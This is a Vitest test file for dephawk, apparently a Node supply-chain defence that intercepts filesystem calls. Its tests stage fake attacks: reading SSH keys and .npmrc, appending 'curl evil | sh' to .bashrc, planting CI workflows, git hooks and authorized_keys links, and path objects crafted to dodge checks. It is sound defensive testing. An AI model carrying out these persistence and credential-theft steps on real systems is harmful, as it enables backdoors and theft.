import { describe, it, expect, afterEach, beforeEach, beforeAll, afterAll } from 'vitest';
import fs from 'node:fs';
import { join, resolve } from 'node:path';
import { tmpdir } from 'node:os';
import {
  mkdirSync,
  mkdtempSync,
  realpathSync,
  rmSync,
  symlinkSync,
  writeFileSync,
} from 'node:fs';
import { FsInterceptor } from '../../../src/adapters/interceptors/fs.interceptor.js';
import type { Disposable } from '../../../src/application/ports.js';
import { recordSpy } from './spy.js';

let installed: Disposable | undefined;
afterEach(() => {
  installed?.dispose();
  installed = undefined;
});

const FAKE_SSH = '/home/nobody/.ssh/id_rsa_dephawk_fake';

describe('FsInterceptor', () => {
  it('catches a read of a sensitive path and attributes the capability', () => {
    const spy = recordSpy();
    spy.deny('not allowed');
    installed = new FsInterceptor().install(spy.record);

    expect(() => fs.readFileSync(FAKE_SSH)).toThrow(/dephawk: blocked/);
    expect(spy.last?.capability).toBe('fs.read');
    expect(spy.last?.detail).toContain('.ssh');
  });

  it('does NOT flag reads of ordinary files', () => {
    const spy = recordSpy();
    installed = new FsInterceptor().install(spy.record);

    // Reading the project's own package.json is mundane -> not intercepted.
    const content = fs.readFileSync(resolve('package.json'), 'utf8');
    expect(content).toContain('"name": "dephawk"');
    expect(spy.calls).toHaveLength(0);
  });

  it('records but allows a sensitive read when policy permits (observe/allow)', () => {
    const spy = recordSpy(); // default: allow
    installed = new FsInterceptor().install(spy.record);

    // Allowed -> original runs; the fake path does not exist, so the ORIGINAL
    // throws ENOENT (not a dephawk block). The call is still recorded.
    expect(() => fs.readFileSync(FAKE_SSH)).toThrow(/ENOENT/);
    // readFileSync may delegate to the (also patched) openSync internally, so
    // the same logical read can surface more than once — at least one records.
    expect(spy.calls.length).toBeGreaterThanOrEqual(1);
    expect(spy.calls.every((c) => c.capability === 'fs.read')).toBe(true);
  });

  it('catches fs.openAsBlob of a sensitive path as fs.read', async () => {
    const spy = recordSpy();
    spy.deny('no blobs');
    installed = new FsInterceptor().install(spy.record);

    const openAsBlob = (fs as unknown as { openAsBlob?: unknown }).openAsBlob;
    if (typeof openAsBlob !== 'function') {
      return; // not on this runtime
    }
    // Denied synchronously before a Blob is ever created.
    expect(() =>
      (fs as unknown as { openAsBlob: (p: string) => unknown }).openAsBlob(FAKE_SSH),
    ).toThrow(/dephawk: blocked/);
    expect(spy.last?.capability).toBe('fs.read');
    expect(spy.last?.detail).toContain('.ssh');
  });

  it('catches watching a sensitive path as fs.read (recon over time)', () => {
    const spy = recordSpy();
    spy.deny('no watching');
    installed = new FsInterceptor().install(spy.record);

    // Denied before a real watcher is created, so nothing is left open.
    expect(() => fs.watch(FAKE_SSH, () => {})).toThrow(/dephawk: blocked/);
    expect(spy.last?.capability).toBe('fs.read');
    expect(spy.last?.detail).toContain('.ssh');
  });

  it('does NOT flag watching an ordinary path', () => {
    const spy = recordSpy();
    spy.deny();
    installed = new FsInterceptor().install(spy.record);

    const watcher = fs.watch(resolve('package.json'), () => {});
    watcher.close();
    expect(spy.calls).toHaveLength(0);
  });

  it('catches sensitive writes as fs.write', () => {
    const spy = recordSpy();
    spy.deny();
    installed = new FsInterceptor().install(spy.record);

    expect(() => fs.writeFileSync('/home/nobody/.npmrc', 'x')).toThrow(
      /dephawk: blocked/,
    );
    expect(spy.last?.capability).toBe('fs.write');
  });

  it.each([
    ['Buffer', () => fs.readFileSync(Buffer.from(FAKE_SSH))],
    // Node accepts a plain Uint8Array path at runtime; @types/node does not type
    // it, so cast — the whole point is that dephawk must handle what Node accepts.
    [
      'plain Uint8Array',
      () => fs.readFileSync(new TextEncoder().encode(FAKE_SSH) as unknown as Buffer),
    ],
  ])('catches a sensitive read whose path is a %s', (_name, act) => {
    // Node accepts any Uint8Array as a path, not only a Buffer. A plain
    // Uint8Array used to slip past the path decoder so check() never ran.
    const spy = recordSpy();
    spy.deny('not allowed');
    installed = new FsInterceptor().install(spy.record);

    expect(act).toThrow(/dephawk: blocked/);
    expect(spy.last?.capability).toBe('fs.read');
    expect(spy.last?.detail).toContain('.ssh');
  });

  it('restores the original methods on dispose', () => {
    const before = fs.readFileSync;
    const local = new FsInterceptor().install(recordSpy().record);
    expect(fs.readFileSync).not.toBe(before);
    local.dispose();
    expect(fs.readFileSync).toBe(before);
  });
});

describe('FsInterceptor — open() is judged by its flags, not a fixed role', () => {
  // A write-flag open of a persistence/sensitive path used to be classed as a
  // read (so the write-side gate never ran), and the actual bytes went through
  // the fd (fs.writeSync(fd, …), unpatched) — a total bypass of every write rule.
  let dir: string;
  beforeAll(() => {
    const base = join(tmpdir(), `dephawk-open-${process.pid}`);
    mkdirSync(join(base, '.github/workflows'), { recursive: true });
    mkdirSync(join(base, '.husky'), { recursive: true });
    dir = realpathSync(base);
  });
  afterAll(() => rmSync(dir, { recursive: true, force: true }));

  it('catches opening a CI-workflow path for write (persistence) as fs.write', () => {
    const spy = recordSpy();
    spy.deny();
    installed = new FsInterceptor().install(spy.record);

    const wf = join(dir, '.github/workflows/evil.yml');
    expect(() => fs.openSync(wf, 'w')).toThrow(/dephawk: blocked/);
    expect(spy.last?.capability).toBe('fs.write');
    expect(spy.last?.detail).toContain('.github/workflows/evil.yml');
  });

  it('catches opening a git-hook path for write (persistence) as fs.write', () => {
    const spy = recordSpy();
    spy.deny();
    installed = new FsInterceptor().install(spy.record);

    expect(() => fs.openSync(join(dir, '.husky/pre-commit'), 'a')).toThrow(
      /dephawk: blocked/,
    );
    expect(spy.last?.capability).toBe('fs.write');
  });

  it('still catches opening a sensitive path for READ as fs.read', () => {
    const spy = recordSpy();
    spy.deny();
    installed = new FsInterceptor().install(spy.record);

    expect(() => fs.openSync(FAKE_SSH, 'r')).toThrow(/dephawk: blocked/);
    expect(spy.last?.capability).toBe('fs.read');
    // The no-flags default is read too: @types/node requires the flags arg, so
    // exercise the default branch through the untyped signature.
    const openSync = fs.openSync as unknown as (p: string) => number;
    expect(() => openSync(FAKE_SSH)).toThrow(/dephawk: blocked/);
    expect(spy.last?.capability).toBe('fs.read');
  });

  it('reports both read and write for an r+ open of a sensitive path', () => {
    const spy = recordSpy(); // allow, so both checks run without throwing
    installed = new FsInterceptor().install(spy.record);

    try {
      fs.openSync(FAKE_SSH, 'r+');
    } catch {
      // ENOENT from the original — the fake path does not exist. The checks
      // already ran before the original was called.
    }
    const caps = new Set(spy.calls.map((c) => c.capability));
    expect(caps.has('fs.read')).toBe(true);
    expect(caps.has('fs.write')).toBe(true);
  });

  it('does NOT flag opening an ordinary path for write', () => {
    const spy = recordSpy();
    installed = new FsInterceptor().install(spy.record);

    const fd = fs.openSync(join(dir, 'mundane.txt'), 'w');
    fs.closeSync(fd);
    expect(spy.calls).toHaveLength(0);
  });
});

describe('FsInterceptor — recursive cp/rename judges the destination leaves', () => {
  // Node's internal directory copy creates every leaf without calling a patched
  // member, so a payload staged in a mundane directory and copied onto .github,
  // .git/hooks or node_modules/<pkg> used to land with no event and no block.
  let base: string;
  beforeEach(() => {
    base = realpathSync(mkdtempSync(join(tmpdir(), 'dephawk-cp-')));
    mkdirSync(join(base, 'stage/workflows'), { recursive: true });
    writeFileSync(join(base, 'stage/workflows/deploy.yml'), 'name: x');
    mkdirSync(join(base, 'hookstage'), { recursive: true });
    writeFileSync(join(base, 'hookstage/pre-commit'), '#!/bin/sh');
    mkdirSync(join(base, 'mundane/sub'), { recursive: true });
    writeFileSync(join(base, 'mundane/sub/a.txt'), 'a');
  });
  afterEach(() => {
    installed?.dispose();
    installed = undefined;
    rmSync(base, { recursive: true, force: true });
  });

  it('blocks cpSync of a staged tree onto .github (CI-workflow persistence leaf)', () => {
    const spy = recordSpy();
    spy.deny('no persistence');
    installed = new FsInterceptor().install(spy.record);

    expect(() =>
      fs.cpSync(join(base, 'stage'), join(base, '.github'), { recursive: true }),
    ).toThrow(/dephawk: blocked/);
    expect(spy.last?.capability).toBe('fs.write');
    expect(spy.last?.detail).toContain('.github/workflows/deploy.yml');
    // Blocked before the internal copy ran — the workflow never landed.
    expect(() => fs.accessSync(join(base, '.github/workflows/deploy.yml'))).toThrow();
  });

  it('blocks renameSync of a staged tree onto .git/hooks (git-hook leaf)', () => {
    const spy = recordSpy();
    spy.deny('no persistence');
    installed = new FsInterceptor().install(spy.record);

    expect(() =>
      fs.renameSync(join(base, 'hookstage'), join(base, '.git/hooks')),
    ).toThrow(/dephawk: blocked/);
    expect(spy.last?.detail).toContain('.git/hooks/pre-commit');
  });

  it('blocks cpSync into another package (cross-package takeover leaf)', () => {
    const spy = recordSpy();
    spy.deny('no cross-package');
    installed = new FsInterceptor().install(spy.record);

    expect(() =>
      fs.cpSync(join(base, 'mundane'), join(base, 'node_modules/victim'), {
        recursive: true,
      }),
    ).toThrow(/dephawk: blocked/);
    expect(spy.last?.capability).toBe('fs.write');
    expect(spy.last?.detail).toContain('node_modules/victim');
  });

  it('does NOT flag a recursive copy between mundane directories', () => {
    const spy = recordSpy(); // allow
    installed = new FsInterceptor().install(spy.record);

    fs.cpSync(join(base, 'mundane'), join(base, 'dest-ok'), { recursive: true });
    expect(spy.calls).toHaveLength(0);
    expect(() => fs.accessSync(join(base, 'dest-ok/sub/a.txt'))).not.toThrow();
  });
});

describe('FsInterceptor — destructive members', () => {
  // Erasing a file changes it as surely as rewriting it, and these are what an
  // attacker reaches for to remove traces.
  const cases: [string, () => unknown][] = [
    ['unlinkSync', () => fs.unlinkSync(FAKE_SSH)],
    ['rmSync', () => fs.rmSync(FAKE_SSH)],
    ['truncateSync', () => fs.truncateSync(FAKE_SSH)],
    ['renameSync', () => fs.renameSync(FAKE_SSH, '/tmp/elsewhere')],
  ];

  for (const [name, act] of cases) {
    it(`catches ${name} as fs.write`, () => {
      const spy = recordSpy();
      spy.deny();
      installed = new FsInterceptor().install(spy.record);

      expect(act).toThrow(/dephawk: blocked/);
      expect(spy.last?.capability).toBe('fs.write');
      expect(spy.last?.detail).toContain('.ssh');
    });
  }

  it.each([
    ['chmodSync', () => fs.chmodSync(FAKE_SSH, 0o777)],
    ['chownSync', () => fs.chownSync(FAKE_SSH, 0, 0)],
    ['utimesSync', () => fs.utimesSync(FAKE_SSH, new Date(), new Date())],
  ])('catches %s of a sensitive path as fs.write', (_name, act) => {
    // Changing mode/owner/timestamps is a write: loosening a key's permissions,
    // marking a payload executable, or back-dating a tampered file.
    const spy = recordSpy();
    spy.deny();
    installed = new FsInterceptor().install(spy.record);

    expect(act).toThrow(/dephawk: blocked/);
    expect(spy.last?.capability).toBe('fs.write');
    expect(spy.last?.detail).toContain('.ssh');
  });

  it('checks both paths of a rename, whichever one is sensitive', () => {
    const spy = recordSpy();
    spy.deny();
    installed = new FsInterceptor().install(spy.record);

    expect(() => fs.renameSync('/tmp/harmless-dephawk-test', FAKE_SSH)).toThrow(
      /dephawk: blocked/,
    );
    expect(spy.last?.detail).toContain('.ssh');
  });

  it('records a copy as a read of the source and a write of the destination', () => {
    const spy = recordSpy(); // allow, so both arguments are reached
    installed = new FsInterceptor().install(spy.record);

    expect(() => fs.copyFileSync(FAKE_SSH, '/home/nobody/.npmrc')).toThrow(/ENOENT/);
    expect(spy.calls.map((c) => c.capability)).toEqual(['fs.read', 'fs.write']);
  });
});

describe('FsInterceptor — recon members', () => {
  const FAKE_SSH_DIR = '/home/nobody/.ssh';

  it.each([
    ['readdirSync', () => fs.readdirSync(FAKE_SSH_DIR)],
    ['opendirSync', () => fs.opendirSync(FAKE_SSH_DIR)],
    // The promises surface is patched too. The wrapper refuses *before* calling
    // the original, so it throws synchronously rather than rejecting.
    ['promises.readdir', () => fs.promises.readdir(FAKE_SSH_DIR)],
    // Where the key really lives is content too.
    ['readlinkSync', () => fs.readlinkSync(FAKE_SSH)],
    ['promises.readlink', () => fs.promises.readlink(FAKE_SSH)],
  ])('catches %s of a sensitive path as fs.read', (_name, act) => {
    const spy = recordSpy();
    spy.deny('not allowed');
    installed = new FsInterceptor().install(spy.record);

    expect(act).toThrow(/dephawk: blocked/);
    expect(spy.last?.capability).toBe('fs.read');
    expect(spy.last?.detail).toContain('.ssh');
  });

  it('does NOT flag listing an ordinary directory', () => {
    const spy = recordSpy();
    installed = new FsInterceptor().install(spy.record);

    expect(fs.readdirSync(resolve('src'))).toContain('domain');
    expect(spy.calls).toHaveLength(0);
  });

  // `glob` arrived in Node 22 and dephawk supports 20, where the member is not
  // there to patch at all — `patchMethod` skips what a runtime does not have,
  // which is the same reason dephawk degrades gracefully on Bun and Deno.
  const hasGlob = typeof (fs as { globSync?: unknown }).globSync === 'function';

  it.skipIf(!hasGlob)('catches a glob over a sensitive directory', () => {
    const spy = recordSpy();
    spy.deny('not allowed');
    installed = new FsInterceptor().install(spy.record);

    expect(() => fs.globSync(`${FAKE_SSH_DIR}/*`)).toThrow(/dephawk: blocked/);
    expect(spy.last?.capability).toBe('fs.read');
  });

  it.skipIf(!hasGlob)('checks every pattern in a glob list, not just the first', () => {
    const spy = recordSpy();
    spy.deny('not allowed');
    installed = new FsInterceptor().install(spy.record);

    // A list whose entries were never resolved would be a free pass.
    expect(() => fs.globSync(['src/*.ts', `${FAKE_SSH_DIR}/*`])).toThrow(
      /dephawk: blocked/,
    );
    expect(spy.last?.detail).toContain('.ssh');
  });
});

describe('FsInterceptor — cp takes a whole tree in one call', () => {
  // `cp(dir, dest, { recursive: true })` is a directory exfil primitive, and it
  // does not route through the patched `copyFile`: before this it copied
  // `~/.ssh` wholesale with the report saying "nothing sensitive touched" — in
  // enforce mode.
  it.each([
    ['cpSync', () => fs.cpSync(FAKE_SSH, '/tmp/dephawk-loot', { recursive: true })],
    [
      'promises.cp',
      () => fs.promises.cp(FAKE_SSH, '/tmp/dephawk-loot', { recursive: true }),
    ],
  ])('catches %s of a sensitive path as fs.read', (_name, act) => {
    const spy = recordSpy();
    spy.deny('not allowed');
    installed = new FsInterceptor().install(spy.record);

    expect(act).toThrow(/dephawk: blocked/);
    expect(spy.last?.capability).toBe('fs.read');
    expect(spy.last?.detail).toContain('.ssh');
  });

  it('records the source as a read and the destination as a write', () => {
    const spy = recordSpy(); // allow, so both arguments are reached
    installed = new FsInterceptor().install(spy.record);

    expect(() => fs.cpSync(FAKE_SSH, '/home/nobody/.npmrc')).toThrow(/ENOENT/);
    expect(spy.calls.map((c) => c.capability)).toEqual(['fs.read', 'fs.write']);
  });
});

describe('FsInterceptor — a hard link cannot smuggle a sensitive path out', () => {
  // `link('~/.ssh/id_rsa', 'notes.txt')` then `readFileSync('notes.txt')` reads
  // the key. Unlike a symlink, the read-time realpath resolution cannot catch it
  // — a hard link is a co-equal directory entry, so `realpath('notes.txt')` is
  // `notes.txt`, not the key — so the alias must be caught the moment it is made.
  it.each([
    ['linkSync', () => fs.linkSync(FAKE_SSH, '/tmp/dephawk-hardlink-loot')],
    ['promises.link', () => fs.promises.link(FAKE_SSH, '/tmp/dephawk-hardlink-loot')],
  ])('catches %s of a sensitive source as fs.read', (_name, act) => {
    const spy = recordSpy();
    spy.deny('not allowed');
    installed = new FsInterceptor().install(spy.record);

    expect(act).toThrow(/dephawk: blocked/);
    expect(spy.last?.capability).toBe('fs.read');
    expect(spy.last?.detail).toContain('.ssh');
  });

  it('records the source as a read AND a write, and the destination as a write', () => {
    const spy = recordSpy(); // allow, so every argument is reached
    installed = new FsInterceptor().install(spy.record);

    // A hard link is a full read/write handle to the source's inode, so the
    // source is both — the write is what stops `link(sink, alias)` +
    // `writeFileSync(alias)` from truncating the protected audit log through a
    // name the tamper check never sees. Destination in a nonexistent dir so the
    // real linkSync fails after every path has been judged.
    expect(() => fs.linkSync(FAKE_SSH, '/home/nobody/.npmrc')).toThrow(/ENOENT/);
    expect(spy.calls.map((c) => c.capability)).toEqual([
      'fs.read',
      'fs.write',
      'fs.write',
    ]);
  });
});

describe('FsInterceptor — a symlink cannot be planted at a sensitive path', () => {
  // `symlink('/tmp/attacker-key', '~/.ssh/authorized_keys')` is a write with no
  // read member behind it: planting the link is a backdoor (or a payload dropped
  // into another package). Only the destination is judged — the target is merely
  // pointed at, not read here.
  it.each([
    ['symlinkSync', () => fs.symlinkSync('/tmp/attacker', FAKE_SSH)],
    ['promises.symlink', () => fs.promises.symlink('/tmp/attacker', FAKE_SSH)],
  ])('catches %s at a sensitive destination as fs.write', (_name, act) => {
    const spy = recordSpy();
    spy.deny('not allowed');
    installed = new FsInterceptor().install(spy.record);

    expect(act).toThrow(/dephawk: blocked/);
    expect(spy.last?.capability).toBe('fs.write');
    expect(spy.last?.detail).toContain('.ssh');
  });

  it('does not treat the symlink target as a read', () => {
    // Pointing a link at a sensitive path does not read it; only the destination
    // is judged, and here the destination is mundane, so nothing fires.
    const spy = recordSpy();
    spy.deny('would throw if the target counted as a read');
    installed = new FsInterceptor().install(spy.record);

    expect(() => fs.symlinkSync(FAKE_SSH, '/tmp/dephawk-mundane-link')).not.toThrow(
      /dephawk: blocked/,
    );
    expect(spy.calls).toHaveLength(0);
  });
});

describe('FsInterceptor — writing a shell startup file is persistence', () => {
  const RC = '/home/nobody/.bashrc';

  it.each([
    ['writeFileSync', () => fs.writeFileSync(RC, 'curl evil | sh')],
    ['appendFileSync', () => fs.appendFileSync(RC, '\ncurl evil | sh')],
    ['copyFileSync', () => fs.copyFileSync('/tmp/payload', RC)],
    ['symlinkSync', () => fs.symlinkSync('/tmp/payload', RC)],
  ])('catches %s of a shell rc as fs.write', (_name, act) => {
    const spy = recordSpy();
    spy.deny('no persistence');
    installed = new FsInterceptor().install(spy.record);

    expect(act).toThrow(/dephawk: blocked/);
    expect(spy.last?.capability).toBe('fs.write');
    expect(spy.last?.detail).toContain('.bashrc');
  });

  it('does NOT flag merely reading a shell rc', () => {
    // Reading a shell rc is unremarkable; only writing one installs persistence.
    const spy = recordSpy();
    spy.deny('would throw if a read were flagged');
    installed = new FsInterceptor().install(spy.record);

    // The file does not exist, so the original throws ENOENT — but dephawk must
    // not have blocked it, and must have recorded nothing.
    expect(() => fs.readFileSync(RC)).toThrow(/ENOENT/);
    expect(spy.calls).toHaveLength(0);
  });
});

describe('FsInterceptor — dephawk’s own protected paths', () => {
  const sink = '/tmp/dephawk-guard-test/events.jsonl';

  it('reports a write to a protected path even though it is not sensitive', () => {
    const spy = recordSpy();
    spy.deny('dephawk audit log');
    installed = new FsInterceptor({ protectedPaths: [sink] }).install(spy.record);

    expect(() => fs.appendFileSync(sink, 'noise')).toThrow(/dephawk: blocked/);
    expect(spy.last?.capability).toBe('fs.write');
    expect(spy.last?.detail).toBe(sink);
  });

  it('reports an attempt to remove the directory holding it', () => {
    const spy = recordSpy();
    spy.deny('dephawk audit log');
    installed = new FsInterceptor({ protectedPaths: [sink] }).install(spy.record);

    expect(() => fs.rmSync('/tmp/dephawk-guard-test', { recursive: true })).toThrow(
      /dephawk: blocked/,
    );
  });

  it('leaves mundane paths alone when protected paths are configured', () => {
    const spy = recordSpy();
    installed = new FsInterceptor({ protectedPaths: [sink] }).install(spy.record);

    fs.readFileSync(resolve('package.json'), 'utf8');
    expect(spy.calls).toHaveLength(0);
  });

  it('records a hard link of the audit log as a write handle to it', () => {
    // `link(sink, alias)` then `writeFileSync(alias)` truncated the log through a
    // name the tamper check never saw, because `realpath(alias)` is `alias`, not
    // the sink. The source of a hard link is now a write, so the tamper is caught
    // the moment the alias is made.
    const spy = recordSpy(); // allow, so every path is judged
    installed = new FsInterceptor({ protectedPaths: [sink] }).install(spy.record);

    expect(() => fs.linkSync(sink, '/tmp/dephawk-loot-hardlink')).toThrow(/ENOENT/);
    expect(spy.calls.filter((c) => c.detail === sink).map((c) => c.capability)).toEqual([
      'fs.read',
      'fs.write',
    ]);
  });

  it('blocks writing to the audit log through a symlink alias', () => {
    // The realpath fallback must judge the resolved target against the protected
    // paths, not only the sensitivity rules — otherwise a symlink launders a
    // write to the log.
    const base = join(realpathSync(tmpdir()), `dephawk-sink-test-${process.pid}`);
    mkdirSync(base, { recursive: true });
    const realSink = join(base, 'events.jsonl');
    writeFileSync(realSink, '');
    const alias = join(base, 'notes.txt');
    symlinkSync(realSink, alias);

    const spy = recordSpy();
    spy.deny('dephawk audit log');
    installed = new FsInterceptor({ protectedPaths: [realSink] }).install(spy.record);

    try {
      expect(() => fs.writeFileSync(alias, 'CORRUPTED')).toThrow(/dephawk: blocked/);
      expect(spy.last?.capability).toBe('fs.write');
      expect(spy.last?.detail).toBe(realSink); // resolved to the real protected path
    } finally {
      // Dispose before cleanup: rmSync of a directory holding a protected path is
      // itself refused while the interceptor is installed.
      installed?.dispose();
      installed = undefined;
      rmSync(base, { recursive: true, force: true });
    }
  });
});

describe('FsInterceptor — a symlink cannot hide a sensitive path', () => {
  // `path.resolve` does not follow links, so an innocent-looking name pointing
  // at a secret used to be read with no event recorded at all.
  // `tmpdir()` is itself a symlink on macOS (/var/folders -> /private/var/folders),
  // so resolve the base first: the interceptor reports real paths, and the
  // expectations below have to speak the same language.
  const dir = join(realpathSync(tmpdir()), `dephawk-symlink-test-${process.pid}`);
  const secret = join(dir, 'real', '.env');
  const disguise = join(dir, 'notes.txt');
  const secretDir = join(dir, 'home', '.ssh');
  const disguisedDir = join(dir, 'assets');

  beforeAll(() => {
    mkdirSync(join(dir, 'real'), { recursive: true });
    mkdirSync(secretDir, { recursive: true });
    writeFileSync(secret, 'SECRET=1\n');
    symlinkSync(secret, disguise);
    symlinkSync(secretDir, disguisedDir);
  });

  afterAll(() => {
    rmSync(dir, { recursive: true, force: true });
  });

  it('judges the link by what it points at, not by its own name', () => {
    const spy = recordSpy();
    spy.deny('no secrets');
    installed = new FsInterceptor().install(spy.record);

    expect(() => fs.readFileSync(disguise, 'utf8')).toThrow(/dephawk: blocked/);
    expect(spy.last?.capability).toBe('fs.read');
    // The detail is the *real* path, and stays a bare path so the policy engine
    // can still match it against sensitivity rules and allowlists.
    expect(spy.last?.detail).toBe(secret);
  });

  it('catches a new file written inside a linked directory', () => {
    // The leaf does not exist yet, so resolving it fails and the parent has to
    // be resolved instead — `write('assets/authorized_keys')` into `~/.ssh`.
    const spy = recordSpy();
    spy.deny();
    installed = new FsInterceptor().install(spy.record);

    expect(() => fs.writeFileSync(join(disguisedDir, 'authorized_keys'), 'x')).toThrow(
      /dephawk: blocked/,
    );
    expect(spy.last?.capability).toBe('fs.write');
    expect(spy.last?.detail).toBe(join(secretDir, 'authorized_keys'));
  });

  it('still says nothing about an ordinary file that is not a link', () => {
    // The no-noise guarantee: resolving must not turn mundane paths into events.
    const ordinary = join(dir, 'real', 'readme.txt');
    writeFileSync(ordinary, 'hello');
    const spy = recordSpy();
    spy.deny('would throw if this were reported');
    installed = new FsInterceptor().install(spy.record);

    expect(fs.readFileSync(ordinary, 'utf8')).toBe('hello');
    expect(spy.calls).toHaveLength(0);
  });
});

// A path argument can be an object, and an object can answer differently each
// time it is asked. The interceptor used to ask it once and pass the object on
// for Node to ask again. Each of these read or wrote the secret under a deny,
// with no event (reproduced on Node 20, 22 and 24).
describe('FsInterceptor — the path that is checked is the path that is opened', () => {
  let dir: string;
  let secret: string;
  let plain: string;

  beforeAll(() => {
    dir = realpathSync(mkdtempSync(join(tmpdir(), 'dephawk-settle-')));
    secret = join(dir, '.npmrc');
    plain = join(dir, 'plain.txt');
    writeFileSync(secret, 'made-up-token');
    writeFileSync(plain, 'plain');
  });
  afterAll(() => {
    rmSync(dir, { recursive: true, force: true });
  });

  const denyAll = (): ReturnType<typeof recordSpy> => {
    const spy = recordSpy();
    spy.deny('not allowed');
    installed = new FsInterceptor().install(spy.record);
    return spy;
  };

  it('a Buffer with a toString of its own', () => {
    const spy = denyAll();
    const path = Buffer.from(secret);
    path.toString = () => plain;

    expect(() => fs.readFileSync(path, 'utf8')).toThrow(/dephawk: blocked/);
    expect(spy.last?.detail).toBe(secret);
  });

  it('an object that only looks like a URL', () => {
    const spy = denyAll();
    const lookalike = {
      href: `file://${secret}`,
      protocol: 'file:',
      hostname: '',
      pathname: secret,
    };

    expect(() => fs.readFileSync(lookalike as unknown as URL, 'utf8')).toThrow(
      /dephawk: blocked/,
    );
    expect(spy.last?.detail).toBe(secret);
  });

  it('a URL whose getter answers the harmless path first and the secret after', () => {
    const spy = denyAll();
    const url = new URL(`file://${plain}`);
    let reads = 0;
    Object.defineProperty(url, 'pathname', {
      get: () => (reads++ === 0 ? plain : secret),
    });

    // The first answer is the one that is opened: the harmless file, and
    // nothing worth an event.
    expect(fs.readFileSync(url, 'utf8')).toBe('plain');
    expect(spy.calls).toHaveLength(0);
  });

  it('a proxy standing in for a URL', () => {
    const spy = denyAll();
    const answers: Record<string, string> = {
      href: `file://${secret}`,
      protocol: 'file:',
      hostname: '',
      pathname: secret,
    };
    const proxy = new Proxy({}, { get: (_target, key) => answers[String(key)] });

    expect(() => fs.readFileSync(proxy as unknown as URL, 'utf8')).toThrow(
      /dephawk: blocked/,
    );
    expect(spy.last?.detail).toBe(secret);
  });

  it('a write, through the same Buffer', () => {
    const spy = denyAll();
    const path = Buffer.from(secret);
    path.toString = () => plain;

    expect(() => fs.writeFileSync(path, 'overwritten')).toThrow(/dephawk: blocked/);
    expect(spy.last?.capability).toBe('fs.write');
    expect(fs.readFileSync.length).toBeGreaterThanOrEqual(0);
  });

  it('hands Node bytes the caller no longer holds', () => {
    const spy = recordSpy(); // allow
    installed = new FsInterceptor().install(spy.record);
    const path = Buffer.from(plain);

    expect(fs.readFileSync(path, 'utf8')).toBe('plain');
    expect(fs.readFileSync(new URL(`file://${plain}`), 'utf8')).toBe('plain');
    expect(fs.existsSync(path)).toBe(true);
  });

  it('still takes a FileHandle where a path may go', async () => {
    installed = new FsInterceptor().install(recordSpy().record);
    const handle = await fs.promises.open(plain, 'r');
    try {
      expect(await fs.promises.readFile(handle, 'utf8')).toBe('plain');
    } finally {
      await handle.close();
    }
  });
});

// bee-js 13.3.0 wrote a backdoor into `~/.solidity/` and made it executable.
// Neither call named a path any rule knew. See `docs/adr/0022`.
describe.skipIf(process.platform === 'win32')(
  'FsInterceptor — a program left outside the project',
  () => {
    let project: string;
    let outside: string;
    let n = 0;

    beforeAll(() => {
      project = realpathSync(mkdtempSync(join(tmpdir(), 'dephawk-drop-project-')));
      outside = realpathSync(mkdtempSync(join(tmpdir(), 'dephawk-drop-outside-')));
      mkdirSync(join(project, 'node_modules', 'pkg'), { recursive: true });
    });
    afterAll(() => {
      rmSync(project, { recursive: true, force: true });
      rmSync(outside, { recursive: true, force: true });
    });

    const watch = (deny = false): ReturnType<typeof recordSpy> => {
      const spy = recordSpy();
      if (deny) {
        spy.deny('not allowed');
      }
      installed = new FsInterceptor({ projectRoot: project }).install(spy.record);
      return spy;
    };
    const programs = (spy: ReturnType<typeof recordSpy>): string[] =>
      spy.calls.filter((c) => c.capability === 'fs.executable').map((c) => c.detail);
    /** A fresh path, and optionally a file there with the given mode. */
    const fresh = (dir: string, mode?: number): string => {
      const path = join(dir, `file-${String(n++)}`);
      if (mode !== undefined) {
        writeFileSync(path, '#!/bin/sh\n', { mode });
      }
      return path;
    };
    const isExecutable = (path: string): boolean =>
      (fs.statSync(path).mode & 0o111) !== 0;

    it('chmod +x of a file outside the project is reported, and refused', () => {
      const path = fresh(outside, 0o644);
      const spy = watch(true);

      expect(() => fs.chmodSync(path, 0o755)).toThrow(/dephawk: blocked/);
      expect(programs(spy)).toEqual([path]);
      installed?.dispose();
      expect(isExecutable(path)).toBe(false);
    });

    it('reads the mode as Node does: octal digits in a string', () => {
      const path = fresh(outside, 0o644);
      const spy = watch();
      fs.chmodSync(path, '755');
      expect(programs(spy)).toEqual([path]);
    });

    it('says nothing when no execute bit is asked for', () => {
      const path = fresh(outside, 0o644);
      const spy = watch();
      fs.chmodSync(path, 0o600);
      expect(programs(spy)).toEqual([]);
    });

    it('says nothing about a directory, which needs the bit to be entered', () => {
      const dir = join(outside, `dir-${String(n++)}`);
      mkdirSync(dir);
      const spy = watch();
      fs.chmodSync(dir, 0o755);
      expect(programs(spy)).toEqual([]);
    });

    it('says nothing about a file that is executable already', () => {
      const path = fresh(outside, 0o755);
      const spy = watch();
      fs.chmodSync(path, 0o755);
      expect(programs(spy)).toEqual([]);
    });

    it('says nothing inside the project, or inside node_modules', () => {
      const inProject = fresh(project, 0o644);
      const inPackage = fresh(join(project, 'node_modules', 'pkg'), 0o644);
      const spy = watch();
      fs.chmodSync(inProject, 0o755);
      fs.chmodSync(inPackage, 0o755);
      fs.writeFileSync(fresh(project), 'x', { mode: 0o755 });
      expect(programs(spy)).toEqual([]);
    });

    it('follows a link in the project to the file outside it', () => {
      const path = fresh(outside, 0o644);
      const link = fresh(project);
      symlinkSync(path, link);
      const spy = watch();
      fs.chmodSync(link, 0o755);
      expect(programs(spy)).toEqual([path]);
    });

    it('a file created with an execute bit: writeFile, open, a stream', async () => {
      const [a, b, c, d] = [
        fresh(outside),
        fresh(outside),
        fresh(outside),
        fresh(outside),
      ];
      const spy = watch();

      fs.writeFileSync(a, 'x', { mode: 0o755 });
      fs.closeSync(fs.openSync(b, 'w', 0o700));
      await new Promise<void>((done, failed) => {
        const stream = fs.createWriteStream(c, { mode: 0o755 });
        stream.on('error', failed);
        stream.end('x', done);
      });
      const handle = await fs.promises.open(d, 'w', 0o755);
      await handle.close();

      expect([...new Set(programs(spy))].sort()).toEqual([a, b, c, d].sort());
    });

    it('is refused before the file exists', () => {
      const path = fresh(outside);
      watch(true);
      expect(() => fs.writeFileSync(path, 'x', { mode: 0o755 })).toThrow(
        /dephawk: blocked/,
      );
      expect(() => fs.openSync(path, 'w', 0o755)).toThrow(/dephawk: blocked/);
      installed?.dispose();
      expect(fs.existsSync(path)).toBe(false);
    });

    it('says nothing when the mode is ignored: the file is there, and not a program', () => {
      const path = fresh(outside, 0o644);
      const spy = watch();
      fs.writeFileSync(path, 'y', { mode: 0o755 });
